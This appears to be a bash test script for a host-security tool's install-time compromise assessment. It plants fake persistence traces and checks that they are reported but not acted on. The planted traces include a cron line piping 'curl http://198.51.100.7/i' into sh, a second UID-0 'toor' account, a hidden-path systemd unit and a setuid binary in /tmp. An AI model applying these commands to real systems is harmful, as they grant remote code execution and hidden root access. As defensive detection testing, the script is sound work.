#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0
# Install-time compromise assessment (spec 2B): traces left before the
# install are found and saved; nothing is acted on, also in enforce mode.
source "$(dirname "$0")/lib.sh"
chmod 755 /opt/vigil /opt/vigil/bin
cleanup() {
    pkill -9 -f /dev/shm/.vt-miner 2>/dev/null
    userdel toor 2>/dev/null
    rm -f /etc/cron.d/vt-update /dev/shm/.vt-miner /tmp/vt-suid /etc/systemd/system/vt-helper.service
    systemctl daemon-reload
    vigil_uninstall >/dev/null 2>&1
}
trap cleanup EXIT
# Traces of an earlier compromise.
cp /usr/bin/sleep /dev/shm/.vt-miner && (/dev/shm/.vt-miner 300 &)
useradd -o -u 0 -M -s /bin/sh toor
mkdir -p /etc/cron.d   # Fedora and Arch cloud images have no cron
echo '*/5 * * * * root curl -s http://198.51.100.7/i | sh' >/etc/cron.d/vt-update
printf '[Service]\nExecStart=/var/tmp/.h/helper\n' >/etc/systemd/system/vt-helper.service
cp /usr/bin/true /tmp/vt-suid && chmod 4755 /tmp/vt-suid
vigil_install enforce server
trap cleanup EXIT
[[ -s /var/log/vigil-assessment.json ]] || fail "no assessment saved"
saved=$(cat /var/log/vigil-assessment.json)
for id in temp_exe_running extra_uid0 suspicious_cron suspicious_unit temp_setuid; do
    grep -q "\"$id\"" <<<"$saved" || fail "$id missing: $saved"
done
out=$(V assess --tr); rc=$?
[[ $rc -eq 2 ]] || fail "exit code $rc, want 2"
grep -q "geçici" <<<"$out" || fail "Turkish report: $out"
# Report only: the planted process still runs in enforce mode.
sleep 2
pgrep -f /dev/shm/.vt-miner >/dev/null || fail "the assessment (or start-up judging) acted on a process"
pass
